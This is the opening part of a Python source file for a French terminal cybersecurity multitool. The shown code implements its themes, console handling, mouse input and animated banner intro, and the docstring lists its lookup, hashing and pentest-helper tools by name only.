#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
CYBERD4TA v3 « Sakura Spectrum » — Cybersecurity Multitool (Python / terminal), by datz
Six themes commutables a chaud (Sakura Blanc, Neon Violet, Matrix Vert, Ambre CRT,
Glace Cyan, Mono), un centre de reglages (animations completes/reduites, vitesse,
intro), la progression (XP, favoris, outils recents) sauvegardee entre les sessions,
intro et animations en petales, navigation moderne (recherche globale, favoris,
acces direct aux pages) et une page d'utilitaires dev supplementaire.
48 outils sur 6 pages, en Python pur (+ requests pour les appels reseau :
DNS-over-HTTPS, RDAP, ipwho.is, HIBP).

Outils 100% hors-ligne : Hash Generator/Identifier, Password Generator/Analyzer (sauf
verif HIBP), Encoder/Decoder, Timestamp, TOTP, HMAC, Passphrase, Base Converter,
Cipher Lab, Hash Cracker local, JWT Decoder, Log Analyzer, Security Headers,
Email Header Analyzer, IOC Extractor, CVSS v3.1 Calculator, Username/Email
Permutator, Default Creds DB, Payload Cheat-Sheet, User-Agent Gen, Methodologie
Pentest, Ports & Services, Credential Mangler, Subnet Calculator, URL Analyzer.

Outils reseau : DNS Records, IP & Domain Lookup, Email Security, WHOIS/RDAP,
Subdomain Discovery (DNS actif), Port Scanner (TCP connect), verification de
fuite HIBP (k-anonymat, 5 caracteres du hash envoyes).

Ressources : touche « r » dans le menu = parcours debutant + liens utiles pour apprendre
la cybersecurite (labs, CTF, cours, references, veille, YouTube, institutions FR).

Usage : python cyberd4ta.py          (ajoute --fast pour sauter l'intro)
Navigation : 100 % a la souris (clic sur les options) ; fleches/Entree en secours.
"""

import base64
import colorsys
import hashlib
import math
import hmac
import ipaddress
import json
import math
import os
import random
import re
import platform
import secrets
import shutil
import socket
import string
import subprocess
import sys
import textwrap
import time
import webbrowser
from datetime import datetime, timezone

# ───────────── Portabilite : UTF-8 force sur toutes les consoles ─────────────
# (evite les UnicodeEncodeError sous Windows cp1252 / locale « C » sous Linux)
os.environ.setdefault("PYTHONIOENCODING", "utf-8")
for _stream in (sys.stdout, sys.stderr):
    try:
        _stream.reconfigure(encoding="utf-8", errors="replace")
    except Exception:
        pass
try:
    sys.stdin.reconfigure(encoding="utf-8", errors="replace")
except Exception:
    pass

# ───────────── Reseau : requests si present, sinon repli sur urllib ─────────────
# Le script n'a ainsi AUCUNE dependance obligatoire : Python 3.8+ suffit.
try:
    import requests
    NET_BACKEND = "requests"
except ImportError:
    import urllib.error
    import urllib.parse
    import urllib.request

    NET_BACKEND = "urllib"

    class _Resp:
        def __init__(self, status, body):
            self.status_code = status
            self._body = body

        @property
        def text(self):
            return self._body.decode("utf-8", errors="replace")

        def json(self):
            return json.loads(self.text)

        def raise_for_status(self):
            if self.status_code >= 400:
                raise RuntimeError(f"HTTP {self.status_code}")

    class _MiniRequests:
        """Sous-ensemble de requests.get() : params, headers, timeout, json(), text."""

        @staticmethod
        def get(url, params=None, headers=None, timeout=10):
            if params:
                url += ("&" if "?" in url else "?") + urllib.parse.urlencode(params)
            hdr = {"User-Agent": "CYBERD4TA/2.0"}
            hdr.update(headers or {})
            req = urllib.request.Request(url, headers=hdr)
            try:
                with urllib.request.urlopen(req, timeout=timeout) as r:
                    return _Resp(r.status, r.read())
            except urllib.error.HTTPError as e:  # comme requests : on rend la reponse 4xx/5xx
                return _Resp(e.code, e.read())

    requests = _MiniRequests()

# ───────────────────────── Couleurs ANSI ─────────────────────────
RESET = "\033[0m"
BOLD = "\033[1m"
DIM = "\033[2m"
# ───── Palette thematique (v3 « Sakura Spectrum ») ─────
# Les quatre teintes de l'interface (DEEP → LIGHT) sont reassignables a chaud
# par apply_theme(). Les statuts ok/bad/warn gardent une couleur stable pour
# rester lisibles quel que soit le theme choisi dans les reglages.
WHITE = "\033[97m"
OK = "\033[38;5;121m"
BAD = "\033[38;5;203m"
WARN = "\033[38;5;221m"
PETAL = "❀"
BLOSSOM = "✿"

# Chaque theme : fg = (DEEP, DARK, MID, LIGHT) · grad = degrade du logo (8 pas)
# · ink = rampe de l'intro (du plus clair au plus sombre) · hi = fond de survol.
THEMES = {
    "sakura": {"label": "Sakura Blanc", "fg": (248, 252, 255, 231),
               "grad": [231, 255, 254, 253, 252, 251, 250, 248],
               "ink": [231, 255, 253, 250, 247, 244, 241], "hi": 255},
    "violet": {"label": "Neon Violet", "fg": (97, 98, 140, 183),
               "grad": [57, 63, 99, 135, 141, 177, 183, 189],
               "ink": [231, 189, 177, 141, 99, 57, 54], "hi": 141},
    "matrix": {"label": "Matrix Vert", "fg": (22, 34, 40, 46),
               "grad": [46, 40, 41, 42, 34, 35, 28, 22],
               "ink": [231, 46, 40, 34, 28, 22, 22], "hi": 40},
    "amber":  {"label": "Ambre CRT", "fg": (130, 172, 214, 220),
               "grad": [220, 214, 215, 208, 209, 172, 166, 130],
               "ink": [231, 223, 214, 208, 172, 130, 94], "hi": 214},
    "ice":    {"label": "Glace Cyan", "fg": (31, 38, 45, 51),
               "grad": [51, 45, 39, 38, 44, 37, 31, 24],
               "ink": [231, 51, 45, 39, 31, 24, 24], "hi": 45},
    "mono":   {"label": "Mono Contraste", "fg": (240, 245, 250, 255),
               "grad": [255, 254, 252, 250, 248, 246, 244, 240],
               "ink": [255, 252, 248, 244, 240, 238, 236], "hi": 252},
}
THEME_ORDER = ["sakura", "violet", "matrix", "amber", "ice", "mono"]
THEME = "sakura"


def apply_theme(key):
    """Reassigne a chaud toute la palette de l'interface."""
    t = THEMES.get(key, THEMES["sakura"])
    g = globals()
    d, da, mi, li = t["fg"]
    g["DEEP"] = f"\033[38;5;{d}m"
    g["DARK"] = f"\033[38;5;{da}m"
    g["MID"] = f"\033[38;5;{mi}m"
    g["LIGHT"] = f"\033[38;5;{li}m"
    g["INFO"] = f"\033[38;5;{mi}m"
    g["GRADIENT"] = list(t["grad"])
    g["INK"] = [f"\033[38;5;{c}m" for c in t["ink"]]
    g["HILITE"] = f"\033[48;5;{t['hi']}m\033[38;5;16m"
    g["COLORS"] = {"ok": OK, "bad": BAD, "warn": WARN, "info": g["INFO"]}
    g["SHADES"] = {0: "", 1: g["DEEP"], 2: g["MID"], 3: g["LIGHT"]}
    g["THEME"] = key


apply_theme("sakura")  # valeurs par defaut (DEEP, DARK, MID, LIGHT, INFO, INK…)

# ───────────────────────── Reglages (animations, theme, intro) ─────────────────────────
# MOTION : "full" (toutes les animations) ou "reduced" (rendu instantane,
# accessibilite / terminaux lents). SPEED : diviseur applique aux delais.
MOTION = "full"
SPEED = 1.0
SPEED_LABELS = {0.6: "Cinematique", 1.0: "Normale", 1.8: "Rapide"}
SPEED_CYCLE = [0.6, 1.0, 1.8]


def _reduced():
    return MOTION == "reduced"


def _nap(d):
    """Pause animee : ignoree en mode reduit, acceleree/ralentie par SPEED."""
    if _reduced() or d <= 0:
        return
    time.sleep(d / SPEED)

IS_WINDOWS = os.name == "nt"
if IS_WINDOWS:
    os.system("")  # active le rendu ANSI sur cmd.exe / PowerShell modernes
    try:  # activation explicite du mode terminal virtuel (Windows 10+)
        import ctypes
        _k32 = ctypes.windll.kernel32
        _h = _k32.GetStdHandle(-11)
        _m = ctypes.c_ulong()
        if _k32.GetConsoleMode(_h, ctypes.byref(_m)):
            _k32.SetConsoleMode(_h, _m.value | 0x0004)
    except Exception:
        pass

TAGS = {"ok": "[+]", "bad": "[-]", "warn": "[!]", "info": "[*]"}
COLORS = {"ok": OK, "bad": BAD, "warn": WARN, "info": INFO}


def say(level, text):
    return f"{COLORS[level]}{TAGS[level]} {text}{RESET}"


def kv(rows):
    """rows: liste de (cle, valeur) -> tableau texte aligne."""
    rows = [(str(k), str(v)) for k, v in rows]
    if not rows:
        return ""
    w = min(34, max(len(k) for k, _ in rows) + 1)
    out = []
    for k, v in rows:
        lines = str(v).split("\n")
        out.append(f"  {MID}{k:<{w}}{RESET} {lines[0]}")
        for extra in lines[1:]:
            out.append(f"  {' ' * w}  {extra}")
    return "\n".join(out)


def clear():
    os.system("cls" if IS_WINDOWS else "clear")


VERSION = "3.0"
ANSI_RE = re.compile(r"\033\[[0-9;]*[A-Za-z]")
GRADIENT = [231, 255, 254, 253, 252, 251, 250, 248]  # blanc pur -> gris, aucune teinte


def grad(i, n):
    """Couleur ANSI 256 du degrade violet pour la ligne i sur n."""
    idx = int(i * (len(GRADIENT) - 1) / max(1, n - 1))
    return f"\033[38;5;{GRADIENT[idx]}m"


def vlen(s):
    """Longueur visible d'une chaine (sans les codes ANSI)."""
    return len(ANSI_RE.sub("", s))


def _win_window_size():
    """Taille REELLE de la fenetre visible (colonnes, lignes) via l'API console Windows."""
    try:
        import ctypes
        from ctypes import wintypes

        class _CSBI(ctypes.Structure):
            _fields_ = [("size", wintypes._COORD), ("cur", wintypes._COORD),
                        ("attr", wintypes.WORD), ("win", wintypes.SMALL_RECT),
                        ("maxsize", wintypes._COORD)]
        info = _CSBI()
        for std in (-11, -12):  # STDOUT puis STDERR
            h = ctypes.windll.kernel32.GetStdHandle(std)
            if ctypes.windll.kernel32.GetConsoleScreenBufferInfo(h, ctypes.byref(info)):
                w = info.win.Right - info.win.Left + 1
                hh = info.win.Bottom - info.win.Top + 1
                if w >= 20 and hh >= 5:
                    return w, hh
    except Exception:
        pass
    return None


def term_size():
    if IS_WINDOWS:
        sz = _win_window_size()
        if sz:
            return sz
    sz = shutil.get_terminal_size((110, 40))
    return sz.columns, sz.lines


def content_w():
    """Largeur des panneaux (menu, onglets, statut)."""
    return max(40, min(term_size()[0] - 4, 100))


def pad_for(width, total=None):
    total = total or term_size()[0]
    return max(0, (total - width) // 2)


def cprint(text="", end="\n"):
    """Affiche une ligne centree horizontalement."""
    sys.stdout.write(" " * pad_for(vlen(text)) + text + end)
    sys.stdout.flush()


def center_block(text):
    """Centre un bloc multi-lignes en gardant l'alignement interne."""
    total = term_size()[0]
    lines = text.split("\n")
    widths = [vlen(l) for l in lines if vlen(l) <= total - 4]
    w = max(widths) if widths else 0
    p = max(0, (total - w) // 2)
    out = []
    for l in lines:
        out.append(" " * (p if vlen(l) <= total - 4 else 2) + l)
    return "\n".join(out)


def fit(s, w):
    return s if len(s) <= w else s[: max(0, w - 1)] + "…"


def box(lines, inner, color=None, title=""):
    """Cadre arrondi. Une ligne 'SEP' dessine un separateur."""
    if color is None:
        color = DARK
    if title:
        t = f" {title} "
        left = 2
        top = (f"{color}╭{'─' * left}{RESET}{BOLD}{LIGHT}{t}{RESET}"
               f"{color}{'─' * max(0, inner - left - len(t))}╮{RESET}")
    else:
        top = f"{color}╭{'─' * inner}╮{RESET}"
    out = [top]
    for l in lines:
        if l == "SEP":
            out.append(f"{color}├{'─' * inner}┤{RESET}")
        else:
            out.append(f"{color}│{RESET}{l}{' ' * max(0, inner - vlen(l))}{color}│{RESET}")
    out.append(f"{color}╰{'─' * inner}╯{RESET}")
    return "\n".join(out)


def stagger_print(text, delay=0.012, max_lines=16):
    lines = text.split("\n")
    for i, line in enumerate(lines):
        print(line)
        if i < max_lines:
            time.sleep(delay)


def decode_reveal(text, delay=0.032, max_lines=40):
    """Affiche un bloc ligne par ligne : chaque ligne apparait d'abord comme
    du bruit (░) avant de se 'dechiffrer' en son vrai contenu. Utilise pour
    le panneau principal et les resultats d'outils, pour que rien ne soit
    jamais simplement 'colle' a l'ecran."""
    lines = text.split("\n")
    if _reduced():
        print(text)
        return
    for i, line in enumerate(lines):
        vis = vlen(line)
        if vis == 0 or i >= max_lines:
            print(line)
            continue
        lead = len(line) - len(line.lstrip(" "))
        content_vis = max(0, vis - lead)
        ghost = " " * lead + f"{DARK}{'·' * content_vis}{RESET}"
        sys.stdout.write(ghost + "\n")
        sys.stdout.flush()
        time.sleep(delay / SPEED)
        _move_up(1)
        sys.stdout.write("\033[2K" + line + "\n")
        sys.stdout.flush()


def loading_bar(label="Analyse en cours", steps=14, delay=0.02):
    if _reduced():
        return
    delay = delay / SPEED
    bar_len = 24
    for i in range(steps + 1):
        filled = int(bar_len * i / steps)
        bar = "❀" * filled + "·" * (bar_len - filled)
        line = f"{INFO}[*] {label}… {MID}[{bar}]{RESET}"
        sys.stdout.write("\r\033[2K" + " " * pad_for(vlen(line)) + line)
        sys.stdout.flush()
        time.sleep(delay)
    sys.stdout.write("\r\033[2K")
    sys.stdout.flush()


def margin():
    """Marge gauche alignee sur le bord des panneaux centres."""
    return " " * pad_for(content_w())


def prompt(label="▶ "):
    return input(margin() + f"{LIGHT}{label}{RESET}")


def pause(msg="── Clique (ou une touche) pour continuer ──"):
    print()
    wait_any(msg)

# ───────────────────────── Entrees : souris + clavier ─────────────────────────
# Toute la navigation se fait au clic (souris) ; les fleches / Entree / molette
# fonctionnent aussi. Aucun numero ni commande a taper.

def interactive_tty():
    return sys.stdin.isatty() and sys.stdout.isatty()


class Terminal:
    """Contexte : clavier lu touche par touche + suivi de la souris (SGR 1006).
    A la sortie, tout est restaure et les evenements souris en attente sont
    purges (sinon ils s'afficheraient dans le prochain champ de saisie)."""

    def __init__(self, motion=True):
        self.motion = motion
        self.fd = None
        self._old = None
        self._wh = None

    def __enter__(self):
        if IS_WINDOWS:
            try:
                import ctypes
                k = ctypes.windll.kernel32
                self._wh = k.GetStdHandle(-10)
                m = ctypes.c_ulong()
                if k.GetConsoleMode(self._wh, ctypes.byref(m)):
                    self._old = m.value
                    # VT input (0x200) + flags etendus (0x80), sans selection rapide (0x40)
                    k.SetConsoleMode(self._wh, (m.value | 0x0200 | 0x0080) & ~0x0040)
            except Exception:
                self._old = None
        else:
            import termios
            import tty
            self.fd = sys.stdin.fileno()
            self._old = termios.tcgetattr(self.fd)
            tty.setcbreak(self.fd)
        mouse = "\033[?1000h" + ("\033[?1003h" if self.motion else "") + "\033[?1006h"
        sys.stdout.write("\033[?25l" + mouse)
        sys.stdout.flush()
        return self

    def __exit__(self, *exc):
        sys.stdout.write("\033[?1006l\033[?1003l\033[?1000l\033[?25h")
        sys.stdout.flush()
        time.sleep(0.04)
        try:
            if IS_WINDOWS:
                import msvcrt
                while msvcrt.kbhit():
                    msvcrt.getwch()
                if self._old is not None:
                    import ctypes
                    ctypes.windll.kernel32.SetConsoleMode(self._wh, self._old)
            elif self._old is not None:
                import termios
                termios.tcflush(self.fd, termios.TCIFLUSH)
                termios.tcsetattr(self.fd, termios.TCSADRAIN, self._old)
        except Exception:
            pass
        return False


def _getch(fd, timeout=None):
    """Un caractere (None si timeout)."""
    if IS_WINDOWS:
        import msvcrt
        if timeout is not None:
            end = time.time() + timeout
            while not msvcrt.kbhit():
                if time.time() >= end:
                    return None
                time.sleep(0.005)
        return msvcrt.getwch()
    import select
    if timeout is not None and not select.select([fd], [], [], timeout)[0]:
        return None
    b = os.read(fd, 1)
    if not b:
        raise EOFError
    c = b[0]
    if c >= 0xC0:
        b += os.read(fd, 1 if c < 0xE0 else 2 if c < 0xF0 else 3)
    return b.decode("utf-8", errors="ignore")


_ARROWS = {"A": "UP", "B": "DOWN", "C": "RIGHT", "D": "LEFT"}


def read_event(fd, timeout=None):
    """Retourne None (timeout) ou :
       ("click", x, y)  clic gauche (relache) · ("move", x, y) survol
       ("key", NOM)     UP DOWN LEFT RIGHT ENTER ESC BACKSPACE ou un caractere ("" = ignore)."""
    ch = _getch(fd, timeout)
    if ch is None:
        return None
    if ch in ("\r", "\n"):
        return ("key", "ENTER")
    if ch in ("\x7f", "\x08"):
        return ("key", "BACKSPACE")
    if ch == "\x03":
        raise KeyboardInterrupt
    if ch in ("\x04", "\x1a"):
        raise EOFError
    if IS_WINDOWS and ch in ("\x00", "\xe0"):
        code = _getch(fd) or ""
        return ("key", {"H": "UP", "P": "DOWN", "K": "LEFT", "M": "RIGHT"}.get(code, ""))
    if ch == "\x1b":
        nxt = _getch(fd, 0.03)
        if nxt is None:
            return ("key", "ESC")
        if nxt == "O":
            return ("key", _ARROWS.get(_getch(fd, 0.03) or "", ""))
        if nxt != "[":
            return ("key", "")
        seq = ""
        while True:
            c = _getch(fd, 0.05)
            if c is None:
                break
            seq += c
            if "@" <= c <= "~":
                break
        if seq.startswith("<") and seq[-1] in "Mm":
            try:
                b, x, y = (int(v) for v in seq[1:-1].split(";"))
            except ValueError:
                return ("key", "")
            if b & 64:  # molette
                return ("key", "UP" if (b & 1) == 0 else "DOWN")
            if b & 32:
                return ("move", x, y)
            if (b & 3) == 0 and seq[-1] == "m":
                return ("click", x, y)
            return ("key", "")
        return ("key", _ARROWS.get(seq, ""))
    if ch < " ":
        return ("key", "")
    return ("key", ch)


def wait_any(msg):
    """Attend un clic ou une touche."""
    line = " " * pad_for(len(msg)) + f"{DIM}{msg}{RESET}"
    if not interactive_tty():
        try:
            input(line)
        except EOFError:
            pass
        return
    sys.stdout.write(line)
    sys.stdout.flush()
    try:
        with Terminal(motion=False) as t:
            while True:
                ev = read_event(t.fd)
                if ev[0] == "click" or (ev[0] == "key" and ev[1]):
                    break
    except EOFError:
        pass
    sys.stdout.write("\n")
    sys.stdout.flush()



# ───────────────────────── Intro / Banniere ─────────────────────────

BANNER = r"""
 ▄████▄▓██   ██▓ ▄▄▄▄   ▓█████  ██▀███  ▓█████▄  ▄▄▄     ▄▄▄█████▓ ▄▄▄      
▒██▀ ▀█ ▒██  ██▒▓█████▄ ▓█   ▀ ▓██ ▒ ██▒▒██▀ ██▌▒████▄   ▓  ██▒ ▓▒▒████▄    
▒▓█    ▄ ▒██ ██░▒██▒ ▄██▒███   ▓██ ░▄█ ▒░██   █▌▒██  ▀█▄ ▒ ▓██░ ▒░▒██  ▀█▄  
▒▓▓▄ ▄██▒░ ▐██▓░▒██░█▀  ▒▓█  ▄ ▒██▀▀█▄  ░▓█▄   ▌░██▄▄▄▄██░ ▓██▓ ░ ░██▄▄▄▄██ 
▒ ▓███▀ ░░ ██▒▓░░▓█  ▀█▓░▒████▒░██▓ ▒██▒░▒████▓  ▓█   ▓██▒ ▒██▒ ░  ▓█   ▓██▒
░ ░▒ ▒  ░ ██▒▒▒ ░▒▓███▀▒░░ ▒░ ░░ ▒▓ ░▒▓░ ▒▒▓  ▒  ▒▒   ▓▒█░ ▒ ░░    ▒▒   ▓▒█░
  ░  ▒  ▓██ ░▒░ ▒░▒   ░  ░ ░  ░  ░▒ ░ ▒░ ░ ▒  ▒   ▒   ▒▒ ░   ░      ▒   ▒▒ ░
░       ▒ ▒ ░░   ░    ░    ░     ░░   ░  ░ ░  ░   ░   ▒    ░        ░   ▒   
░ ░     ░ ░      ░         ░  ░   ░        ░          ░  ░              ░  ░
░       ░ ░           ░                  ░
""".strip("\n").split("\n")
BANNER_W = max(len(l) for l in BANNER)

PETAL_CHARS = "❀✿❁⋆·°˖"       # pluie de petales (remplace l'ancien flux "matrix")
GLITCH_CHARS = "❀✿❁⋆·°˖*"     # scintillement petales (remplace l'ancien glitch hexa)
SHADES = {0: "", 1: DEEP, 2: MID, 3: LIGHT}
INTRO_W = 56


def _move_up(n):
    if n > 0:
        sys.stdout.write(f"\033[{n}A")


def banner_is_big():
    cols, rows = term_size()
    return cols >= BANNER_W + 2 and rows >= 36


def compact_banner():
    """Version courte (3 lignes) pour les petites fenetres."""
    title = "C Y B E R D 4 T A"
    inner = len(title) + 10
    letters = "".join(f"{BOLD}{grad(i, len(title))}{ch}" for i, ch in enumerate(title))
    top = f"{DARK}╭{'─' * inner}╮{RESET}"
    mid = f"{DARK}│{RESET}{' ' * 5}{letters}{RESET}{' ' * 5}{DARK}│{RESET}"
    bot = f"{DARK}╰{'─' * inner}╯{RESET}"
    return [top, mid, bot]


def _banner_colors():
    n = len(BANNER)
    return [f"{BOLD}{grad(i, n)}" for i in range(n)]


def _paint_banner(colors):
    p = " " * pad_for(BANNER_W)
    for line, col in zip(BANNER, colors):
        sys.stdout.write("\033[2K" + p + col + line + RESET + "\n")
    sys.stdout.flush()


def _repaint_banner(colors):
    _move_up(len(BANNER))
    _paint_banner(colors)


def print_banner_static():
    """Banniere affichee en permanence, centree, sur chaque ecran (version figee,
    conservee pour les cas ou l'animation doit etre sautee)."""
    if banner_is_big():
        _paint_banner(_banner_colors())
    else:
        for line in compact_banner():
            cprint(line)


def banner_sweep(step=3, delay=0.013, cycles=3):
    """Un trait de lumiere fait des allers-retours continus sur la banniere :
    ce n'est plus un seul passage qui se fige, mais une animation en boucle
    (type radar/Cylon) tant que l'ecran reste affiche."""
    if _reduced():
        _paint_banner(_banner_colors())
        return
    delay = delay / SPEED
    if not banner_is_big():
        return compact_banner_sweep(delay=delay, cycles=cycles)
    colors = _banner_colors()
    h = len(BANNER)
    p = " " * pad_for(BANNER_W)
    frames_oneway = (BANNER_W + 6) // step + 1
    sys.stdout.write("\n" * h)
    pos, direction = -3, 1
    for _ in range(frames_oneway * 2 * cycles):
        _move_up(h)
        for y, line in enumerate(BANNER):
            out = []
            for x, ch in enumerate(line):
                if ch == " ":
                    out.append(" ")
                    continue
                d = abs(x - pos)
                if d <= 1:
                    out.append(f"{BOLD}{WHITE}{ch}")
                elif d <= 3:
                    out.append(f"{BOLD}{LIGHT}{ch}")
                else:
                    out.append(colors[y] + ch)
            sys.stdout.write("\033[2K" + p + "".join(out) + RESET + "\n")
        sys.stdout.flush()
        time.sleep(delay)
        pos += direction * step
        if pos > BANNER_W + 3:
            direction = -1
        elif pos < -3:
            direction = 1
    _move_up(h)
    _paint_banner(colors)


def compact_banner_sweep(delay=0.022, cycles=3):
    """Version animee de la banniere compacte (petits terminaux) : un eclat
    fait des allers-retours continus sur les lettres."""
    title = "C Y B E R D 4 T A"
    inner = len(title) + 10
    n = len(title)
    top = f"{DARK}╭{'─' * inner}╮{RESET}"
    bot = f"{DARK}╰{'─' * inner}╯{RESET}"
    p = " " * pad_for(inner + 2)
    cprint(top)
    sys.stdout.write("\n")
    f, direction = -3, 1
    frames_oneway = n + 6
    for _ in range(frames_oneway * 2 * cycles):
        letters = []
        for i, ch in enumerate(title):
            if ch == " ":
                letters.append(" ")
                continue
            d = abs(i - f)
            col = f"{BOLD}{WHITE}" if d == 0 else f"{BOLD}{LIGHT}" if d <= 2 else f"{BOLD}{grad(i, n)}"
            letters.append(col + ch)
        mid = f"{DARK}│{RESET}{' ' * 5}" + "".join(letters) + RESET + f"{' ' * 5}{DARK}│{RESET}"
        _move_up(1)
        sys.stdout.write("\033[2K" + p + mid + "\n")
        sys.stdout.flush()
        time.sleep(delay)
        f += direction
        if f > n + 3:
            direction = -1
        elif f < -3:
            direction = 1
    cprint(bot)


def matrix_preroll(duration=1.2, rows=10):
    """Pluie de caracteres avec traînees, sur toute la largeur."""
    width = min(term_size()[0] - 2, 110)
    p = " " * pad_for(width)
    heads = [random.randint(-rows, rows) for _ in range(width)]
    grid = [[0] * width for _ in range(rows)]
    chars = [[" "] * width for _ in range(rows)]
    end = time.time() + duration
    first = True
    while time.time() < end:
        if not first:
            _move_up(rows)
        first = False
        for y in range(rows):
            for x in range(width):
                if grid[y][x] > 0:
                    grid[y][x] -= 1
        for x in range(width):
            y = heads[x]
            if 0 <= y < rows:
                grid[y][x] = 3
                chars[y][x] = random.choice(PETAL_CHARS)
            heads[x] = y + 1 if y < rows + random.randint(0, 6) else random.randint(-rows, 0)
        for y in range(rows):
            buf, last = [], -1
            for x in range(width):
                g = grid[y][x]
                if g != last:
                    buf.append(SHADES[g])
                    last = g
                buf.append(chars[y][x] if g else " ")
            sys.stdout.write("\033[2K" + p + "".join(buf) + RESET + "\n")
        sys.stdout.flush()
        time.sleep(0.04)
    _move_up(rows)
    for _ in range(rows):
        sys.stdout.write("\033[2K\n")
    _move_up(rows)
    sys.stdout.flush()


def reveal_banner(delay=0.010, glitch_zone=8):
    """Le logo se materialise de gauche a droite, precede d'une zone de bruit."""
    lines = BANNER
    height = len(lines)
    p = " " * pad_for(BANNER_W)
    colors = _banner_colors()
    sys.stdout.write("\n" * height)
    for f in range(BANNER_W + glitch_zone + 1):
        _move_up(height)
        for i, line in enumerate(lines):
            cutoff = max(0, min(len(line), f - glitch_zone))
            glitch_end = max(0, min(len(line), f))
            revealed = line[:cutoff]
            glitch_src = line[cutoff:glitch_end]
            glitch = "".join(ch if ch == " " else random.choice(GLITCH_CHARS) for ch in glitch_src)
            sys.stdout.write("\033[2K" + p + colors[i] + revealed + RESET + LIGHT + glitch + RESET + "\n")
        sys.stdout.flush()
        time.sleep(delay)
    _repaint_banner(colors)


def crt_flicker(passes=4):
    """Allumage d'ecran CRT : le logo clignote avant de se stabiliser."""
    n = len(BANNER)
    for i in range(passes):
        col = DIM if i % 2 == 0 else f"{BOLD}{LIGHT}"
        _repaint_banner([col] * n)
        time.sleep(0.06)
    _repaint_banner(_banner_colors())


def scan_sweep():
    """Un trait lumineux balaie le logo de haut en bas."""
    base = _banner_colors()
    n = len(BANNER)
    for r in range(n):
        colors = list(base)
        colors[r] = f"{BOLD}{WHITE}"
        if r > 0:
            colors[r - 1] = f"{BOLD}{LIGHT}"
        _repaint_banner(colors)
        time.sleep(0.05)
    _repaint_banner(base)


def typewriter(text, delay=0.012, color=DARK, center=True):
    sys.stdout.write(" " * pad_for(vlen(text)) if center else "")
    for ch in text:
        sys.stdout.write(f"{color}{ch}{RESET}")
        sys.stdout.flush()
        time.sleep(delay)
    print()


def expand_rule(width=None, char="━", color=DARK, delay=0.008):
    """Une ligne qui s'etire depuis le centre."""
    w = width or content_w()
    for k in range(2, w + 1, 2):
        sys.stdout.write("\r\033[2K" + " " * pad_for(k) + f"{color}{char * k}{RESET}")
        sys.stdout.flush()
        time.sleep(delay)
    print()


HEX = "0123456789ABCDEF"

TAGLINES = [
    "Comprendre l'attaque pour mieux se defendre",
    "Observe. Analyse. Protege.",
    "Chaque outil est une lecon",
    "La curiosite est ta meilleure arme",
]

TIPS = [
    "Un mot de passe long bat un mot de passe complexe : quatre mots au hasard valent mieux que P@ssw0rd!",
    "MD5 et SHA-1 ne protegent plus les mots de passe : prefere bcrypt ou Argon2, lents par conception.",
    "Un hash n'est pas un chiffrement : il ne se dechiffre pas, il se devine. D'ou l'interet du sel.",
    "Base64 et ROT13 sont des encodages, pas de la securite : n'importe qui les inverse en une seconde.",
    "Un JWT n'est pas chiffre : son payload est lisible par tous. Seule la signature garantit l'integrite.",
    "SPF sans DMARC n'empeche pas l'usurpation de ton domaine : les trois se completent.",
    "HSTS force le HTTPS : sans lui, la toute premiere requete peut encore etre interceptee.",
    "Le TOTP change toutes les 30 secondes, mais le secret Base32 doit, lui, rester prive a vie.",
    "Le 2FA par application TOTP resiste mieux que le SMS, expose au SIM swapping.",
    "Avec HIBP et le k-anonymat, seuls 5 caracteres du hash quittent ta machine, jamais le mot de passe.",
    "Un sous-domaine oublie est souvent la porte d'entree la plus facile d'une organisation.",
    "Chaque bit d'entropie en plus double le travail d'un attaquant : la longueur paie plus que la bizarrerie.",
    "Des centaines d'echecs de connexion depuis une seule IP dans les logs : le brute-force classique.",
    "Un FILETIME Windows compte des intervalles de 100 ns depuis le 1er janvier 1601.",
]

ALIAS_NOUNS = ["CORBEAU", "RENARD", "SPHINX", "ORACLE", "FAUCON", "GOLEM", "LYNX", "DAEMON", "LOUP", "ECLAIREUR"]
ALIAS_ADJ = ["SPECTRAL", "FURTIF", "NOCTURNE", "BINAIRE", "QUANTIQUE", "SILENCIEUX", "CRYPTIQUE", "VIOLET", "OBSCUR", "PHANTOME"]


def _hide_cursor():
    sys.stdout.write("\033[?25l")
    sys.stdout.flush()


def _show_cursor():
    sys.stdout.write("\033[?25h")
    sys.stdout.flush()


def _erase(n):
    """Efface n lignes vers le haut et replace le curseur au debut du bloc."""
    _move_up(n)
    for _ in range(n):
        sys.stdout.write("\033[2K\n")
    _move_up(n)
    sys.stdout.flush()


def script_fingerprint():
    """SHA-256 reel de ce fichier (None si illisible). Sert de 'cle' a l'animation :
    si le script est modifie, la cle change. Aucune donnee personnelle."""
    try:
        with open(os.path.abspath(__file__), "rb") as f:
            return hashlib.sha256(f.read()).hexdigest().upper()
    except Exception:
        return None


def shimmer(text, base=None, delay=0.016):
    """Un reflet lumineux traverse le texte une fois, qui se fige en clair."""
    if base is None:
        base = MID
    if _reduced():
        cprint(f"{BOLD}{LIGHT}{text}{RESET}")
        return
    delay = delay / SPEED
    p = " " * pad_for(len(text))
    n = len(text)
    for f in range(-4, n + 5):
        out = []
        for i, ch in enumerate(text):
            d = abs(i - f)
            if d == 0:
                c = f"{BOLD}{WHITE}"
            elif d <= 2:
                c = f"{BOLD}{LIGHT}"
            else:
                c = base
            out.append(c + ch)
        sys.stdout.write("\r\033[2K" + p + "".join(out) + RESET)
        sys.stdout.flush()
        time.sleep(delay)
    sys.stdout.write("\r\033[2K" + p + f"{BOLD}{LIGHT}{text}{RESET}\n")
    sys.stdout.flush()


def ripple_intro(tagline="", fps=30):
    """Intro « Onde » en 5 actes, plein ecran (~17 s, passable d'un clic ou d'une touche) :
       1. GOUTTES     : des gouttes tombent sur l'ecran et ouvrent des ondes qui se croisent ;
       2. ONDE MERE   : une grande onde part du centre et REVELE le logo a son passage ;
       3. MODULES     : les 5 pages d'outils se chargent, chacune lancant une pulsation ;
       4. ECLAT       : un reflet de lumiere balaie le logo, l'ecran respire ;
       5. IMPLOSION   : les ondes se resserrent, tout se dissout dans un dernier eclat.
    Ecran alternatif (aucune trace dans l'historique) ; taille lue en direct."""
    if not interactive_tty() or _reduced():
        return
    cols, rows = term_size()
    w, h = max(20, cols - 1), max(8, rows)
    delay = 1.0 / fps / SPEED
    ink = list(INK)
    FLASH = f"{BOLD}{WHITE}"

    # ---------- mise en page ----------
    if cols >= BANNER_W + 2 and rows >= 30:        # meme regle que la page d'accueil
        logo = list(BANNER)
        lcol = [f"{BOLD}{grad(i, len(logo))}" for i in range(len(logo))]
    else:
        logo = [ANSI_RE.sub("", l) for l in compact_banner()]
        lcol = None
    L, npg = len(logo), len(PAGES)
